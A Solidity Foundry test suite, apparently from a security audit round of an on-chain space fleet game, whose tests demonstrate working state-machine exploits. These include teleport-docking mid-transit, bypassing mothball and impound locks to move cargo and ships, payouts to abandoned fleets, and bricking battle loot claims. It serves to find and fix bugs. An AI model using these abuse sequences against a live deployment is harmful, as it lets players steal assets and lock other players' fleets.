// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {FleetStateMachine} from "../src/core/FleetStateMachine.sol";
import {FleetRoster} from "../src/core/FleetRoster.sol";
import {ShipHullRegistry} from "../src/core/ShipHullRegistry.sol";
import {CargoLedger} from "../src/core/CargoLedger.sol";
import {FuelToken} from "../src/core/FuelToken.sol";
import {DirectionTokens} from "../src/core/DirectionTokens.sol";
import {GameConfig} from "../src/core/GameConfig.sol";
import {ShipModuleManager} from "../src/core/ShipModuleManager.sol";
import {ShipRepair} from "../src/core/ShipRepair.sol";
import {PlanetNFT} from "../src/world/PlanetNFT.sol";
import {PlanetDocking} from "../src/world/PlanetDocking.sol";
import {Exploration} from "../src/world/Exploration.sol";
import {DeepSpaceTrade} from "../src/world/DeepSpaceTrade.sol";
import {DerelictSalvage} from "../src/world/DerelictSalvage.sol";
import {SnapshotCombat} from "../src/combat/SnapshotCombat.sol";
import {LocalBlockhashBeacon} from "../src/beacon/LocalBlockhashBeacon.sol";
import {ICoordHasher} from "../src/interfaces/ICoordHasher.sol";
import {IFleetState} from "../src/interfaces/IFleetState.sol";
import {CombatMath} from "../src/libraries/CombatMath.sol";

contract Blast4Hasher is ICoordHasher {
    function hashCoord(int32 x, int32 y, int32 z, bytes32 salt) external pure returns (bytes32) {
        return keccak256(abi.encodePacked(x, y, z, salt));
    }
}

/// @notice Round4 Blast 4/5: state-machine abuse. Passing assertions = abuse SUCCEEDED (bug evidence);
///         expectRevert = guard that actually holds (卡點).
contract Round4Blast4Test is Test {
    FleetStateMachine fsm;
    FleetRoster roster;
    ShipHullRegistry hulls;
    CargoLedger ledger;
    FuelToken fuel;
    DirectionTokens tokens;
    GameConfig config;
    PlanetNFT planets;
    PlanetDocking docking;
    Exploration exploration;
    DeepSpaceTrade deepTrade;
    DerelictSalvage salvage;
    SnapshotCombat combat;
    ShipModuleManager modules;
    ShipRepair repair;
    Blast4Hasher hasher;

    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    bytes32 salt = keccak256("blast4");

    function setUp() public {
        vm.warp(1_700_000_000);
        vm.roll(10_000);
        fsm = new FleetStateMachine();
        roster = new FleetRoster(address(fsm));
        hulls = new ShipHullRegistry();
        fuel = new FuelToken();
        tokens = new DirectionTokens();
        config = new GameConfig();
        ledger = new CargoLedger(address(fsm), address(tokens));
        planets = new PlanetNFT();
        docking = new PlanetDocking(address(fsm), 8);
        hasher = new Blast4Hasher();
        exploration = new Exploration(
            address(new LocalBlockhashBeacon()), address(fsm), address(fuel), address(planets), address(hasher)
        );
        deepTrade = new DeepSpaceTrade(address(fsm), address(ledger), address(fuel), address(config));
        salvage = new DerelictSalvage(address(fsm), address(ledger), address(fuel), address(config));
        combat = new SnapshotCombat(address(fsm), address(roster), address(ledger), address(fuel));
        modules = new ShipModuleManager(address(fsm), address(ledger), address(hulls), address(fuel), address(tokens));
        repair = new ShipRepair(address(fsm), address(roster), address(ledger), address(fuel), address(planets));

        ledger.setGameConfig(address(config));
        ledger.setFuelToken(address(fuel));
        ledger.setShipHullRegistry(address(hulls));
        ledger.setFleetRoster(address(roster));
        ledger.setAuthorizedModule(address(this), true);
        ledger.setAuthorizedModule(address(combat), true);
        ledger.setAuthorizedModule(address(modules), true);
        ledger.setAuthorizedModule(address(deepTrade), true);
        ledger.setAuthorizedModule(address(salvage), true);
        ledger.setAuthorizedModule(address(repair), true);
        ledger.setDefaultHomePlanet(1, 99, keccak256("home"));

        fsm.setFuelToken(address(fuel));
        fsm.setLockReaders(address(ledger), address(modules));
        fsm.setPlanetDocking(address(docking));
        address[8] memory mods = [
            address(docking), address(exploration), address(combat), address(ledger),
            address(modules), address(deepTrade), address(salvage), address(repair)
        ];
        for (uint256 i = 0; i < mods.length; i++) fsm.setAuthorizedModule(mods[i], true);

        roster.setShipHullRegistry(address(hulls));
        roster.setCargoLedger(address(ledger));
        roster.setShipModuleManager(address(modules));
        roster.setAuthorizedModule(address(combat), true);
        roster.setAuthorizedModule(address(repair), true);

        docking.setPlanets(address(planets));
        docking.setCargoLedger(address(ledger));
        docking.setGameConfig(address(config));
        modules.setFleetRoster(address(roster));
        modules.setCoordHasher(address(hasher));
        modules.setPlanets(address(planets));
        modules.setPlanetDocking(address(docking));
        salvage.setPlanetDocking(address(docking));
        planets.setMinter(address(exploration), true);
        fuel.setMinter(address(exploration), true);
        tokens.setOperator(address(ledger), true);
        tokens.setOperator(address(this), true);

        fuel.mint(alice, 1_000_000e18);
        fuel.mint(bob, 1_000_000e18);
        vm.startPrank(alice);
        fuel.approve(address(fsm), type(uint256).max);
        fuel.approve(address(ledger), type(uint256).max);
        fuel.approve(address(exploration), type(uint256).max);
        fuel.approve(address(deepTrade), type(uint256).max);
        vm.stopPrank();
        vm.startPrank(bob);
        fuel.approve(address(fsm), type(uint256).max);
        fuel.approve(address(ledger), type(uint256).max);
        fuel.approve(address(deepTrade), type(uint256).max);
        vm.stopPrank();
    }

    function _fleet(address owner, uint32 sector, int32 x) internal returns (uint256 fid) {
        fid = fsm.createFleet(owner, sector, hasher.hashCoord(x, 0, 0, salt));
    }

    function _ships(uint256 fid, uint256 n, uint256 hp) internal {
        for (uint256 i = 0; i < n; i++) {
            roster.appendShipUnit(
                fid, 101,
                CombatMath.ShipUnit({shipClass: IFleetState.ShipClass.Assault, hp: hp, maxHp: 100, attack: 20, shield: 10})
            );
        }
    }

    function _state(uint256 fid) internal view returns (IFleetState.FleetState) {
        return fsm.getFleetInfo(fid).state;
    }

    // 1) InTransit: explore cancels transit (orphan active transit), re-move, teleport-dock anywhere.
    function test_Blast4_InTransitExploreCancelsTransitAndDockTeleport() public {
        uint256 fid = _fleet(alice, 7, 0);
        vm.prank(alice);
        fsm.initiateMove(fid, 8, keccak256("dest"), 1000, 0, 0, "");
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.InTransit));

        // 卡點: repeat initiateMove while InTransit reverts (transition matrix)
        vm.prank(alice);
        vm.expectRevert();
        fsm.initiateMove(fid, 8, keccak256("dest"), 10, 0, 0, "");

        // BUG: explore while InTransit succeeds at ORIGIN coord, flips to IdleExposed
        vm.prank(alice);
        exploration.exploreChunk(fid, 0, 0, 0, salt);
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.IdleExposed), "explore cancelled transit");
        assertTrue(fsm.getTransitInfo(fid).active, "orphan transit still active");

        // 卡點: completeMove now bricked
        vm.warp(block.timestamp + 100_000);
        vm.prank(alice);
        vm.expectRevert(abi.encodeWithSelector(IFleetState.TransitNotActive.selector, fid));
        fsm.completeMove(fid);

        // BUG: immediate second departure long before original arrival logic matters
        vm.prank(alice);
        fsm.initiateMove(fid, 9, keccak256("dest2"), 1000, 0, 0, "");
        // BUG: dock at arbitrary planet mid-transit, no sector/arrival check
        uint256 pid = planets.mintPlanet(alice, 1, 12345, 10_000, 2);
        vm.prank(alice);
        docking.dockAtPlanet(fid, pid, 0);
        assertEq(fsm.getFleetInfo(fid).dockedPlanetId, pid, "teleport-docked mid-transit");
        assertTrue(fsm.getTransitInfo(fid).active, "transit orphaned again");
    }

    // 2) SignalLost: explore unfreezes without ZK recovery; DeepSpaceTrade settles while SignalLost.
    function test_Blast4_SignalLostExploreAndTrade() public {
        uint256 fid = _fleet(alice, 7, 1600);
        fsm.transitionState(fid, IFleetState.FleetState.Stealth);
        fsm.transitionState(fid, IFleetState.FleetState.SignalLost);
        vm.prank(alice);
        exploration.exploreChunk(fid, 1600, 0, 0, salt);
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.IdleExposed), "SignalLost bypassed ZK recovery");

        uint256 seller = _fleet(alice, 7, 3200);
        uint256 buyer = _fleet(bob, 7, 4800);
        ledger.creditFleetCargo(seller, 2, 100);
        fsm.transitionState(seller, IFleetState.FleetState.Stealth);
        fsm.transitionState(seller, IFleetState.FleetState.SignalLost);
        vm.prank(alice);
        uint256 offer = deepTrade.createTradeOffer(seller, buyer, 2, 40, 10e18, uint64(block.timestamp + 1 days));
        vm.prank(bob);
        deepTrade.settleTradeOffer(offer);
        assertEq(ledger.getFleetCargo(buyer, 2), 40, "trade settled from SignalLost fleet");
    }

    // 3) finalizeExplore has NO state check: commit -> abandon (Derelict) -> finalize still pays relay.
    function test_Blast4_FinalizeExploreAfterDerelict() public {
        uint256 fid = _fleet(alice, 7, 6400);
        vm.prank(alice);
        (bytes32 chunkId,) = exploration.exploreChunk(fid, 6400, 0, 0, salt);
        vm.prank(alice);
        fsm.abandonFleet(fid);
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.Derelict));
        uint256 before = fuel.balanceOf(alice);
        vm.roll(block.number + 5);
        vm.warp(block.timestamp + 60);
        exploration.finalizeExplore(chunkId, "");
        assertGt(fuel.balanceOf(alice), before, "relay (+spawn bonus if spawned) paid to derelict explorer");
        // 卡點: repeat finalize reverts
        vm.expectRevert(abi.encodeWithSelector(Exploration.AlreadyFinalized.selector, chunkId));
        exploration.finalizeExplore(chunkId, "");
    }

    // 4) Mothball: docked-only entries ignore mothball (unload/load/split), tow-home & abandon bypass lock.
    function test_Blast4_MothballAbuse() public {
        uint256 pid = planets.mintPlanet(alice, 1, 7, 10_000, 2);
        uint256 fid = _fleet(alice, 7, 8000);
        _ships(fid, 2, 100);
        ledger.creditFleetCargo(fid, 2, 50);
        vm.startPrank(alice);
        docking.dockAtPlanet(fid, pid, 0);
        fsm.mothballFleet(fid);
        // BUG: unload cargo while mothballed (only LootLocked checked)
        ledger.unloadCargo(fid, pid, 2, 50);
        vm.stopPrank();
        assertEq(tokens.balanceOf(alice, 2), 50, "mothballed unload");
        // BUG: split ship out of mothballed fleet
        uint256 target = _fleet(alice, 7, 9600);
        vm.prank(alice);
        roster.splitShipFromFleet(fid, 1, target);
        assertEq(roster.getRosterLength(target), 1, "mothballed split");
        // BUG: paid tow teleports mothballed fleet home, still mothballed, before 24h unlock
        vm.prank(alice);
        ledger.towFleetToDefaultPlanet(fid);
        assertEq(fsm.getFleetInfo(fid).dockedPlanetId, 1, "mothballed towed home");
        assertTrue(fsm.isFleetMothballed(fid));
        // BUG: repeat tow while already docked at home burns another 50 FUEL (no docked/zone check)
        uint256 bal = fuel.balanceOf(alice);
        vm.prank(alice);
        ledger.towFleetToDefaultPlanet(fid);
        assertEq(fuel.balanceOf(alice), bal - 50e18, "repeat tow burn");

        // BUG: direct abandonFleet while mothballed (flag never cleared)
        uint256 fid2 = _fleet(alice, 7, 11200);
        vm.startPrank(alice);
        docking.dockAtPlanet(fid2, pid, 0);
        fsm.mothballFleet(fid2);
        fsm.abandonFleet(fid2);
        vm.stopPrank();
        assertEq(uint8(_state(fid2)), uint8(IFleetState.FleetState.Derelict));
        assertTrue(fsm.isFleetMothballed(fid2), "derelict+mothballed zombie flag");
    }

    // 5) mothballFleet has no state check: mothball a CombatLocked docked fleet -> battle transitions brick.
    function test_Blast4_MothballCombatLockedBricksBattle() public {
        uint256 pid = planets.mintPlanet(alice, 1, 7, 10_000, 2);
        uint256 fid = _fleet(alice, 7, 12800);
        vm.startPrank(alice);
        docking.dockAtPlanet(fid, pid, 0);
        vm.stopPrank();
        fsm.transitionState(fid, IFleetState.FleetState.CombatLocked);
        vm.prank(alice);
        fsm.mothballFleet(fid); // BUG: succeeds mid-combat-lock
        vm.expectRevert(abi.encodeWithSelector(FleetStateMachine.FleetIsMothballed.selector, fid));
        fsm.transitionState(fid, IFleetState.FleetState.InBattle); // revealOrder would revert here
    }

    // 6) Tow impound: dock/split/load/abandon all bypass; only guard-using entries block.
    function test_Blast4_TowImpoundEscape() public {
        uint256 pid = planets.mintPlanet(alice, 1, 7, 10_000, 2);
        uint256 fid = _fleet(alice, 7, 14400);
        _ships(fid, 2, 100);
        ledger.setFleetHullModel(fid, 101);
        vm.startPrank(alice);
        docking.dockAtPlanet(fid, pid, 0);
        modules.installModule(fid, modules.MODULE_TOW());
        modules.refillTowModule(fid);
        docking.undock(fid);
        modules.activateEmergencyTow(fid, 14400, 0, 0, salt, pid);
        vm.stopPrank();
        assertTrue(modules.isTowImpounded(fid));
        assertTrue(ledger.isLootLocked(fid));
        assertEq(fsm.getFleetInfo(fid).dockedPlanetId, 0);

        // 卡點: move/explore/trade guard blocks impounded
        vm.prank(alice);
        vm.expectRevert(abi.encodeWithSelector(FleetStateMachine.FleetIsLootLocked.selector, fid));
        fsm.initiateMove(fid, 7, keccak256("x"), 10, 0, 0, "");

        // BUG: dock at planet while impounded (zero-berth rule bypassed)
        vm.prank(alice);
        docking.dockAtPlanet(fid, pid, 0);
        assertEq(fsm.getFleetInfo(fid).dockedPlanetId, pid, "impounded docked");
        // BUG: split ship out of impounded fleet to clean fleet
        uint256 target = _fleet(alice, 7, 16000);
        vm.prank(alice);
        roster.splitShipFromFleet(fid, 1, target);
        assertEq(roster.getRosterLength(target), 1, "impounded split escape");
        // BUG: load cargo while impounded+lootlocked
        tokens.mint(alice, 2, 30);
        vm.prank(alice);
        ledger.loadCargo(fid, pid, 2, 30);
        assertEq(ledger.getFleetCargo(fid, 2), 30, "impounded load");
        // BUG: direct fsm.abandonFleet bypasses ShipModuleManager impound check
        vm.prank(alice);
        fsm.abandonFleet(fid);
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.Derelict));
        assertTrue(modules.isTowImpounded(fid), "impound record orphaned on derelict");
    }

    // 7) Derelict: owner splits ships out directly (bypass scan/decay salvage), deep-space repair derelict.
    function test_Blast4_DerelictSplitAndRepair() public {
        uint256 fid = _fleet(alice, 7, 17600);
        _ships(fid, 2, 50);
        vm.prank(alice);
        fsm.abandonFleet(fid);
        uint256 target = _fleet(alice, 7, 19200);
        vm.prank(alice);
        roster.splitShipFromFleet(fid, 1, target);
        assertEq(roster.getRosterLength(target), 1, "ship rescued from own derelict, no salvage decay");
        // BUG: deep-space emergency repair on Derelict fleet (only InTransit+docked checked)
        tokens.mint(alice, 1, 10000);
        vm.prank(alice);
        (uint256 restored,,) = repair.deepSpaceEmergencyRepair(fid, 0);
        assertGt(restored, 0, "derelict repaired");
    }

    // 8) InBattle: cargo transfer (attacker not lootlocked) + deep-space repair mid-battle;
    //    defender abandon after reveal bricks claimLoot/_unlockBattle forever.
    function test_Blast4_InBattleAbuseAndAbandonBricksLoot() public {
        uint256 att = _fleet(alice, 7, 20800);
        uint256 def = _fleet(bob, 7, 22400);
        uint256 attAlt = _fleet(alice, 7, 24000);
        _ships(att, 1, 100);
        _ships(def, 1, 100);
        ledger.creditFleetCargo(att, 2, 80);
        ledger.creditFleetCargo(def, 2, 100);
        uint8[] memory order = new uint8[](1);
        order[0] = 0;
        bytes32 commit = keccak256(abi.encodePacked(order, salt));
        vm.prank(alice);
        uint256 battleId = combat.initiateCombatLock(att, def, commit);
        combat.revealOrder(battleId, order, salt);
        assertEq(uint8(_state(att)), uint8(IFleetState.FleetState.InBattle));

        // BUG: attacker transfers cargo out mid-battle (only InTransit/Derelict/lootlock checked)
        vm.prank(alice);
        ledger.transferFleetCargo(att, attAlt, 2, 80);
        assertEq(ledger.getFleetCargo(attAlt, 2), 80, "InBattle cargo transfer");
        // 卡點: defender lootlocked transfer reverts
        vm.prank(bob);
        vm.expectRevert();
        ledger.transferFleetCargo(def, attAlt, 2, 1);

        // BUG: defender abandons InBattle -> Derelict; claimLoot then always reverts in _unlockBattle
        vm.prank(bob);
        fsm.abandonFleet(def);
        vm.roll(block.number + 3);
        vm.expectRevert(); // Derelict -> IdleExposed invalid transition
        combat.claimLoot(battleId);
        vm.roll(block.number + 300);
        vm.expectRevert(); // timeout unlock also bricked
        combat.unlockCargoOnTimeout(battleId);
        assertEq(uint8(_state(att)), uint8(IFleetState.FleetState.InBattle), "attacker stuck InBattle");
        assertTrue(ledger.isLootLocked(def), "defender lootlock stuck");
    }

    // 9) markDerelict by third party on InTransit / InBattle after idle window (lastActionAt stale).
    function test_Blast4_MarkDerelictInTransitAndInBattle() public {
        uint256 fid = _fleet(alice, 7, 25600);
        vm.prank(alice);
        fsm.initiateMove(fid, 8, keccak256("far"), 100000, 0, 0, "");
        vm.warp(block.timestamp + 8 days);
        vm.prank(bob);
        salvage.markDerelict(fid);
        assertEq(uint8(_state(fid)), uint8(IFleetState.FleetState.Derelict), "in-transit fleet marked derelict");
        assertTrue(fsm.getTransitInfo(fid).active, "orphan transit on derelict");

        uint256 fid2 = _fleet(alice, 7, 27200);
        fsm.transitionState(fid2, IFleetState.FleetState.CombatLocked);
        fsm.transitionState(fid2, IFleetState.FleetState.InBattle);
        vm.warp(block.timestamp + 8 days);
        vm.prank(bob);
        salvage.markDerelict(fid2);
        assertEq(uint8(_state(fid2)), uint8(IFleetState.FleetState.Derelict), "in-battle fleet marked derelict");
    }

    // 10) 卡點 matrix: entries that DO block (guard/state) — repeat actions that revert.
    function test_Blast4_GuardsThatHold() public {
        // Derelict: move/explore/trade/dock/tow all revert
        uint256 dead = _fleet(alice, 7, 28800);
        vm.prank(alice);
        fsm.abandonFleet(dead);
        vm.startPrank(alice);
        vm.expectRevert();
        fsm.initiateMove(dead, 7, keccak256("x"), 10, 0, 0, "");
        vm.expectRevert();
        exploration.exploreChunk(dead, 28800, 0, 0, salt);
        vm.expectRevert();
        ledger.towFleetToDefaultPlanet(dead);
        vm.expectRevert();
        docking.dockAtPlanet(dead, 1, 0);
        vm.expectRevert();
        fsm.abandonFleet(dead); // repeat abandon
        vm.stopPrank();

        // InBattle: move/explore/dock/tow revert
        uint256 fid = _fleet(alice, 7, 30400);
        fsm.transitionState(fid, IFleetState.FleetState.CombatLocked);
        fsm.transitionState(fid, IFleetState.FleetState.InBattle);
        vm.startPrank(alice);
        vm.expectRevert();
        fsm.initiateMove(fid, 7, keccak256("x"), 10, 0, 0, "");
        vm.expectRevert();
        exploration.exploreChunk(fid, 30400, 0, 0, salt);
        vm.expectRevert();
        ledger.towFleetToDefaultPlanet(fid);
        vm.expectRevert();
        docking.dockAtPlanet(fid, 1, 0);
        vm.stopPrank();

        // Mothball: move/explore/undock/unmothball-early revert
        uint256 pid = planets.mintPlanet(alice, 1, 7, 10_000, 2);
        uint256 mf = _fleet(alice, 7, 32000);
        vm.startPrank(alice);
        docking.dockAtPlanet(mf, pid, 0);
        fsm.mothballFleet(mf);
        vm.expectRevert();
        fsm.initiateMove(mf, 7, keccak256("x"), 10, 0, 0, "");
        vm.expectRevert();
        exploration.exploreChunk(mf, 32000, 0, 0, salt);
        vm.expectRevert();
        docking.undock(mf);
        vm.expectRevert();
        fsm.unmothballFleet(mf);
        vm.expectRevert();
        fsm.mothballFleet(mf); // repeat mothball
        vm.stopPrank();
    }
}
